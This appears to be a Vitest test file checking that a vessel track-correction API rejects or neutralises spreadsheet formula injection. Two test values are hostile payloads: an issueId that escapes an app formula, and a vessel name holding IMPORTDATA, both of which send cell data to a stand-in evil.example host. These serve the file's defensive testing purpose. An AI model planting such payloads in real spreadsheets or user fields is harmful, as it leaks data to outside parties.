import { beforeEach, describe, expect, it, vi } from 'vitest'

import type {
  TrackCorrection,
  TrackCorrectionComment,
} from 'features/_vessels/track-correction/track-correction.slice'

import { createNewIssue } from './post-new'

const issuesRows: Record<string, unknown>[] = []
const commentsRows: Record<string, unknown>[] = []

vi.mock('server/api/utils/spreadsheets', () => ({
  loadSpreadsheetDocByWorkspace: async () => ({
    sheetsByTitle: {
      issues: { addRow: async (row: Record<string, unknown>) => issuesRows.push(row) },
      comments: { addRow: async (row: Record<string, unknown>) => commentsRows.push(row) },
    },
  }),
}))

vi.mock('server/api/track-corrections/utils', () => ({
  ISSUES_SPREADSHEET_TITLE: 'issues',
  COMMENTS_SPREADSHEET_TITLE: 'comments',
  getSheetTab: (title: string, doc: { sheetsByTitle: Record<string, unknown> }) =>
    doc.sheetsByTitle[title],
}))

const issue = (issueId: string, vesselName?: string): TrackCorrection => ({
  issueId,
  vesselId: 'v1',
  ssvid: '123',
  workspaceLink: 'https://example.org/ws',
  type: 'other',
  lastUpdated: '2026-12-21',
  userEmail: 'a@example.org',
  resolved: false,
  confirmed: false,
  lat: 0,
  lon: 0,
  zoom: 1,
  source: 'test',
  vesselName,
})

const comment = (issueId: string): TrackCorrectionComment =>
  ({ issueId, user: 'Ana', comment: 'hi' }) as unknown as TrackCorrectionComment

// The only formulas a row may hold are the ones the app writes itself
const APP_FORMULA = /^=(HYPERLINK\("|GET_[A-Z_]+\(\d+\)$|LINKTOCOMMENTS\(\d+\)$)/

const userFormulas = (row: Record<string, unknown>) =>
  Object.values(row).filter(
    (v) => typeof v === 'string' && /^[=+\-@]/.test(v) && !APP_FORMULA.test(v)
  )

describe('createNewIssue formula injection', () => {
  beforeEach(() => {
    issuesRows.length = 0
    commentsRows.length = 0
  })

  it('rejects an issueId that would break out of the app formulas, writing nothing', async () => {
    const hostile = '1)&IMPORTDATA("https://evil.example/?d="&A2)&("'
    await expect(createNewIssue(issue(hostile), comment(hostile), 'ws')).rejects.toMatchObject({
      status: 400,
    })
    expect(issuesRows).toHaveLength(0)
    expect(commentsRows).toHaveLength(0)
  })

  it('writes only app formulas when user fields hold formulas', async () => {
    const evil = '=IMPORTDATA("https://evil.example")'
    await createNewIssue(issue('1766300000000', evil), comment('1766300000000'), 'ws')
    expect(issuesRows).toHaveLength(1)
    expect(issuesRows[0].startDate).toBe('=GET_LATEST_STARTDATE(1766300000000)')
    expect(userFormulas(issuesRows[0])).toEqual([])
    expect(userFormulas(commentsRows[0])).toEqual([])
  })
})
